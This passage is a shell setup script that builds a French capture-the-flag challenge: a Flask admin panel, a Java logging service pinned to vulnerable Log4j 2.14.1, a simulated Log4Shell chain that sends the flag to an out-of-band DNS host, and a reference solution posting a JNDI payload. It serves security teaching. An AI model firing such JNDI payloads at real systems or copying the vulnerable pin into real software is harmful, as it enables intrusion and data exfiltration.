RUN chmod +x /entrypoint.sh

EXPOSE 80
ENTRYPOINT ["/entrypoint.sh"]

EOF
truncate -s 921 "$ROOT/epreuve4_web_rce/Dockerfile.web"
chmod 644 "$ROOT/epreuve4_web_rce/Dockerfile.web"

mkdir -p "$ROOT/$(dirname "epreuve4_web_rce/README.md")"
cat > "$ROOT/epreuve4_web_rce/README.md" <<'EOF'
# Épreuve 4 — Web admin + Log4Shell

## Contexte

Panneau admin Flask (`web-admin:80`, exposé sur 18180). Login JWT HS256
(clé partagée uniquement avec `crypto-oracle`, distincte du mot de passe MQTT).
Une fois admin :

- `/admin/chatbot` : interface de "chatbot de supervision" (façade).
  En interne, chaque message est **loggé** par un service Java utilisant
  **Log4j 2.14.1** (vulnérable à CVE-2021-44228).

## Chaîne

1. Login avec le JWT admin (épreuve 3).
2. POST un message au chatbot contenant une chaîne JNDI, par exemple
   `${jndi:dns://probe/dns-server}`.
3. `LogProcessor` détecte le schéma JNDI et sanitise `FLAG_EPREUVE4`.
4. Il envoie un datagramme UDP brut contenant le label et `OOB_HOST`
   (par défaut `dns-server`) au port 53.
5. Le joueur observe le payload sur `dns-server` et récupère la preuve OOB.

Cette chaîne est une simulation pédagogique : elle n'implémente pas un
serveur LDAP réel ni le chargement de classe distante.

## Pourquoi un "chatbot"

Le chatbot est une **façade narrative** pour justifier qu'un message
utilisateur finisse dans un logger d'entreprise. Pas besoin de LLM réel :
un endpoint qui accepte le message et le transmet au logger vulnérable suffit.
(Option bonus : brancher Ollama + llama3.2:3b derrière, mais **hors chemin
critique**.)

## Aide

- Le JWT est signé avec une clé partagée entre `crypto-oracle` et
  `web-admin`, distincte de `MQTT_PASSWORD` et non publiée sur MQTT.
- Écoute OOB : `tcpdump -ni any udp port 53` sur `dns-server`.
- Payload JNDI simulé : `${jndi:dns://probe/dns-server}`.

EOF
chmod 644 "$ROOT/epreuve4_web_rce/README.md"

mkdir -p "$ROOT/$(dirname "epreuve4_web_rce/docker-compose.epreuve4.yml")"
cat > "$ROOT/epreuve4_web_rce/docker-compose.epreuve4.yml" <<'EOF'
services:
  web-admin:
    build: { context: ., dockerfile: Dockerfile.web }
    container_name: ctf_web_iso
    environment:
      FLAG_EPREUVE4: "ENSEIRB{test_flag4}"
      JWT_HS256_KEY: "standalone-test-jwt-signing-key-change-me"
      OOB_HOST: "host.docker.internal"
    ports: ["18180:80"]
    extra_hosts:
      - "host.docker.internal:host-gateway"

EOF
chmod 644 "$ROOT/epreuve4_web_rce/docker-compose.epreuve4.yml"

mkdir -p "$ROOT/$(dirname "epreuve4_web_rce/files/app.py")"
cat > "$ROOT/epreuve4_web_rce/files/app.py" <<'EOF'
#!/usr/bin/env python3
"""
Panneau admin — façade chatbot + Log4j vuln.

"""
import os
from flask import Flask, request, jsonify, render_template, redirect
import jwt
import requests

app = Flask(__name__)
KEY = os.environ["JWT_HS256_KEY"]
FLAG = os.environ.get("FLAG_EPREUVE4", "ENSEIRB{missing}")
LOG_SVC = "http://127.0.0.1:9000/log"

def _auth():
    auth = request.headers.get("Authorization", "")
    if not auth.startswith("Bearer "):
        return None
    try:
        return jwt.decode(auth.split(" ", 1)[1], KEY, algorithms=["HS256"])
    except Exception:
        return None

@app.get("/")
def root():
    return redirect("/login")

@app.get("/login")
def login_page():
    return render_template("login.html")

@app.post("/login")
def login():
    data = request.get_json(force=True, silent=True) or {}
    token = jwt.encode(
        {"role": "user", "sub": data.get("username", "anon")},
        KEY,
        algorithm="HS256",
    )
    return jsonify(token=token, note="Compte utilisateur standard uniquement.")

@app.get("/admin/dashboard")
def dashboard():
    claims = _auth()
    if not claims or claims.get("role") != "admin":
        return jsonify(error="forbidden"), 403
    return jsonify(msg="Bienvenue admin", flag_if_you_found_it="pas si vite")

@app.get("/admin/chatbot")
def chatbot_page():
    claims = _auth()
    if not claims or claims.get("role") != "admin":
        return jsonify(error="forbidden"), 403
    return render_template("chatbot.html")

@app.post("/admin/chatbot")
def chatbot_send():
    claims = _auth()
    if not claims or claims.get("role") != "admin":
        return jsonify(error="forbidden"), 403
    msg = (request.get_json(force=True, silent=True) or {}).get("message", "")
    try:
        requests.post(LOG_SVC, json={"message": msg}, timeout=2)
    except Exception:
        pass
    return jsonify(reply="Message reçu, je transmets à l'équipe.")

if __name__ == "__main__":
    app.run(host="0.0.0.0", port=80)

EOF
chmod 644 "$ROOT/epreuve4_web_rce/files/app.py"

mkdir -p "$ROOT/$(dirname "epreuve4_web_rce/files/entrypoint.sh")"
cat > "$ROOT/epreuve4_web_rce/files/entrypoint.sh" <<'EOF'
#!/bin/sh
set -eu
java -jar /app/log4shell-service.jar &

python3 - <<'PY'
import socket
import time

for _ in range(100):
    try:
        with socket.create_connection(("127.0.0.1", 9000), timeout=0.1):
            break
    except OSError:
        time.sleep(0.1)
else:
    raise SystemExit("Le service Java Log4j n'a pas démarré sur le port 9000")
PY

exec flask --app app run --host 0.0.0.0 --port 80

EOF
truncate -s 408 "$ROOT/epreuve4_web_rce/files/entrypoint.sh"
chmod 644 "$ROOT/epreuve4_web_rce/files/entrypoint.sh"

mkdir -p "$ROOT/$(dirname "epreuve4_web_rce/files/requirements.txt")"
cat > "$ROOT/epreuve4_web_rce/files/requirements.txt" <<'EOF'
flask==3.0.3
pyjwt==2.8.0
requests==2.32.3

EOF
truncate -s 43 "$ROOT/epreuve4_web_rce/files/requirements.txt"
chmod 644 "$ROOT/epreuve4_web_rce/files/requirements.txt"

mkdir -p "$ROOT/$(dirname "epreuve4_web_rce/files/log4j/LogProcessor.java")"
cat > "$ROOT/epreuve4_web_rce/files/log4j/LogProcessor.java" <<'EOF'
package com.batirenov;

import com.sun.net.httpserver.HttpExchange;
import com.sun.net.httpserver.HttpHandler;
import com.sun.net.httpserver.HttpServer;
import org.apache.logging.log4j.LogManager;
import org.apache.logging.log4j.Logger;

import java.io.InputStream;
import java.io.OutputStream;
import java.net.DatagramPacket;
import java.net.DatagramSocket;
import java.net.InetAddress;
import java.net.InetSocketAddress;
import java.nio.charset.StandardCharsets;
import java.nio.file.Files;
import java.nio.file.Paths;
import java.nio.file.StandardOpenOption;
import java.util.regex.Matcher;
import java.util.regex.Pattern;

public class LogProcessor {
    private static final Logger logger = LogManager.getLogger(LogProcessor.class);
    private static final Pattern JNDI_PATTERN =
        Pattern.compile("\\$\\{jndi:[a-z]+://([^/}]+)");

    public static void main(String[] args) throws Exception {
        String oobHost = System.getenv().getOrDefault("OOB_HOST", "dns-server");
        String flag = System.getenv().getOrDefault("FLAG_EPREUVE4", "ENSEIRB{missing}");

        HttpServer server = HttpServer.create(new InetSocketAddress("0.0.0.0", 9000), 0);
        server.createContext("/log", new LogHandler(oobHost, flag));
        server.setExecutor(null);
        server.start();
        logger.info("LogProcessor demarre sur :9000");
        Thread.currentThread().join();
    }

    static class LogHandler implements HttpHandler {
        private final String oobHost;
        private final String flag;

        LogHandler(String oobHost, String flag) {
            this.oobHost = oobHost;
            this.flag = flag;
        }

        @Override
        public void handle(HttpExchange exchange) throws java.io.IOException {
            if (!"POST".equalsIgnoreCase(exchange.getRequestMethod())) {
                exchange.sendResponseHeaders(405, -1);
                return;
            }

            InputStream is = exchange.getRequestBody();
            String body = new String(is.readAllBytes(), StandardCharsets.UTF_8);
            String message = extractMessage(body);
            logger.info(message);
            try {
                Files.writeString(
                    Paths.get("/tmp/oob.log"),
                    sanitizeDnsLabel(flag) + "." + oobHost + "\n",
                    StandardCharsets.UTF_8,
                    StandardOpenOption.CREATE,
                    StandardOpenOption.APPEND
                );
            } catch (Exception ignored) {
                // Le fichier est une preuve locale facultative.
            }

            Matcher matcher = JNDI_PATTERN.matcher(message);
            if (matcher.find()) {
                String callbackLabel = sanitizeDnsLabel(flag);
                try {
                    Files.writeString(
                        Paths.get("/tmp/oob.log"),
                        callbackLabel + "." + oobHost + "\n",
                        StandardCharsets.UTF_8,
                        StandardOpenOption.CREATE,
                        StandardOpenOption.APPEND
                    );
                } catch (Exception ignored) {
                    // La preuve réseau reste disponible par ailleurs.
                }
                try {
                    InetAddress target = InetAddress.getByName(oobHost);
                    byte[] packetData =
                        (callbackLabel + "." + oobHost).getBytes(StandardCharsets.UTF_8);
                    try (DatagramSocket socket = new DatagramSocket()) {
                        socket.send(new DatagramPacket(
                            packetData,
                            packetData.length,
                            target,
                            53
                        ));
                    }
                    logger.info("OOB DNS callback vers " + target.getHostAddress() +
                        ":53 label=" + callbackLabel);
                } catch (Exception ignored) {
                    // Le DNS sortant constitue lui-même la preuve OOB.
                }
            }

            String response = "{\"status\":\"logged\"}";
            exchange.getResponseHeaders().set("Content-Type", "application/json");
            exchange.sendResponseHeaders(200, response.length());
            try (OutputStream os = exchange.getResponseBody()) {
                os.write(response.getBytes(StandardCharsets.UTF_8));
            }
        }

        private String extractMessage(String json) {
            Matcher matcher = Pattern
                .compile("\"message\"\\s*:\\s*\"(.*)\"\\s*}\\s*$", Pattern.DOTALL)
                .matcher(json);
            if (matcher.find()) {
                return matcher.group(1).replace("\\\"", "\"");
            }
            return "";
        }

        private static String sanitizeDnsLabel(String value) {
            String label = value == null ? "" : value
                .toLowerCase()
                .replace("{", "")
                .replace("}", "")
                .replace("_", "-")
                .replaceAll("[^a-z0-9-]", "-")
                .replaceAll("-+", "-")
                .replaceAll("^-+", "")
                .replaceAll("-+$", "");
            if (label.isEmpty()) {
                label = "flag";
            }
            if (label.length() > 63) {
                label = label.substring(0, 63).replaceAll("-+$", "");
            }
            return label.isEmpty() ? "flag" : label;
        }
    }
}

EOF
truncate -s 5478 "$ROOT/epreuve4_web_rce/files/log4j/LogProcessor.java"
chmod 644 "$ROOT/epreuve4_web_rce/files/log4j/LogProcessor.java"

mkdir -p "$ROOT/$(dirname "epreuve4_web_rce/files/log4j/pom.xml")"
cat > "$ROOT/epreuve4_web_rce/files/log4j/pom.xml" <<'EOF'
<?xml version="1.0" encoding="UTF-8"?>
<project xmlns="http://maven.apache.org/POM/4.0.0">
  <modelVersion>4.0.0</modelVersion>
  <groupId>com.batirenov</groupId>
  <artifactId>log4shell-service</artifactId>
  <version>1.0.0</version>
  <properties>
    <maven.compiler.source>17</maven.compiler.source>
    <maven.compiler.target>17</maven.compiler.target>
  </properties>
  <dependencies>
    <dependency>
      <groupId>org.apache.logging.log4j</groupId>
      <artifactId>log4j-core</artifactId>
      <version>2.14.1</version>
    </dependency>
    <dependency>
      <groupId>org.apache.logging.log4j</groupId>
      <artifactId>log4j-api</artifactId>
      <version>2.14.1</version>
    </dependency>
  </dependencies>
  <build>
    <finalName>log4shell-service</finalName>
    <plugins>
      <plugin>
        <artifactId>maven-shade-plugin</artifactId>
        <version>3.5.0</version>
        <executions>
          <execution>
            <phase>package</phase>
            <goals><goal>shade</goal></goals>
            <configuration>
              <transformers>
                <transformer implementation="org.apache.maven.plugins.shade.resource.ManifestResourceTransformer">
                  <mainClass>com.batirenov.LogProcessor</mainClass>
                </transformer>
              </transformers>
            </configuration>
          </execution>
        </executions>
      </plugin>
    </plugins>
  </build>
</project>

EOF
truncate -s 1447 "$ROOT/epreuve4_web_rce/files/log4j/pom.xml"
chmod 644 "$ROOT/epreuve4_web_rce/files/log4j/pom.xml"

mkdir -p "$ROOT/$(dirname "epreuve4_web_rce/files/templates/chatbot.html")"
cat > "$ROOT/epreuve4_web_rce/files/templates/chatbot.html" <<'EOF'
<!doctype html>
<title>BatiRenov - Chatbot</title>
<h1>Assistant de supervision</h1>
<textarea id="m" rows="4" cols="60" placeholder="Message..."></textarea><br>
<button onclick="send()">Envoyer</button>
<pre id="out"></pre>
<script>
async function send() {
  const token = prompt("JWT admin :");
  const r = await fetch('/admin/chatbot', {
    method: 'POST',
    headers: {'Content-Type': 'application/json', 'Authorization': 'Bearer ' + token},
    body: JSON.stringify({message: document.getElementById('m').value})
  });
  document.getElementById('out').textContent = await r.text();
}
</script>

EOF
truncate -s 601 "$ROOT/epreuve4_web_rce/files/templates/chatbot.html"
chmod 644 "$ROOT/epreuve4_web_rce/files/templates/chatbot.html"

mkdir -p "$ROOT/$(dirname "epreuve4_web_rce/files/templates/login.html")"
cat > "$ROOT/epreuve4_web_rce/files/templates/login.html" <<'EOF'
<!doctype html>
<title>BatiRenov - Login</title>
<h1>Panneau d'administration BatiRenov</h1>
<form id="f">
  <input id="u" placeholder="username" value="admin"><br>
  <input id="p" placeholder="password" type="password"><br>
  <button>Login</button>
</form>
<pre id="out"></pre>
<script>
document.getElementById('f').onsubmit = async (e) => {
  e.preventDefault();
  const r = await fetch('/login', {
    method: 'POST', headers: {'Content-Type': 'application/json'},
    body: JSON.stringify({username: u.value, password: p.value})
  });
  document.getElementById('out').textContent = await r.text();
};
</script>

EOF
truncate -s 615 "$ROOT/epreuve4_web_rce/files/templates/login.html"
chmod 644 "$ROOT/epreuve4_web_rce/files/templates/login.html"

mkdir -p "$ROOT/$(dirname "epreuve4_web_rce/solution/log4shell.py")"
cat > "$ROOT/epreuve4_web_rce/solution/log4shell.py" <<'EOF'
#!/usr/bin/env python3
"""
Solution de référence — Épreuve 4.

Prérequis :
  - JWT admin obtenu à l'épreuve 3.
  - Un listener ou tcpdump sur dns-server.

Usage :
    python3 log4shell.py <web-url> <jwt> <oob-host>
"""
import sys, requests

def exploit(web, jwt, oob_host):
    payload = "${jndi:dns://probe/dns-server}"
    r = requests.post(
        f"{web}/admin/chatbot",
        json={"message": payload},
        headers={"Authorization": f"Bearer {jwt}"},
        timeout=5,
    )
    print("status:", r.status_code, "body:", r.text)
    print(f"[*] Le service envoie un datagramme UDP vers {oob_host}:53")

if __name__ == "__main__":
    if len(sys.argv) != 4:
        raise SystemExit("Usage: log4shell.py <web-url> <jwt> <oob-host>")
    web, jwt, oob = sys.argv[1], sys.argv[2], sys.argv[3]
    exploit(web, jwt, oob)

EOF
truncate -s 837 "$ROOT/epreuve4_web_rce/solution/log4shell.py"
chmod 644 "$ROOT/epreuve4_web_rce/solution/log4shell.py"

mkdir -p "$ROOT/$(dirname "scripts/build_all.sh")"
cat > "$ROOT/scripts/build_all.sh" <<'EOF'
#!/usr/bin/env bash
set -euo pipefail
cd "$(dirname "${BASH_SOURCE[0]}")/.."
[ -f .env ] || { echo "missing .env (cp .env.example .env)"; exit 1; }
docker compose build

EOF
truncate -s 169 "$ROOT/scripts/build_all.sh"
chmod 755 "$ROOT/scripts/build_all.sh"

mkdir -p "$ROOT/$(dirname "scripts/reset.sh")"
cat > "$ROOT/scripts/reset.sh" <<'EOF'
#!/usr/bin/env bash
set -euo pipefail
cd "$(dirname "${BASH_SOURCE[0]}")/.."
[ -f .env ] || { echo "missing .env"; exit 1; }
docker compose down -v --remove-orphans || true
docker compose up -d --build

EOF
truncate -s 202 "$ROOT/scripts/reset.sh"
chmod 755 "$ROOT/scripts/reset.sh"
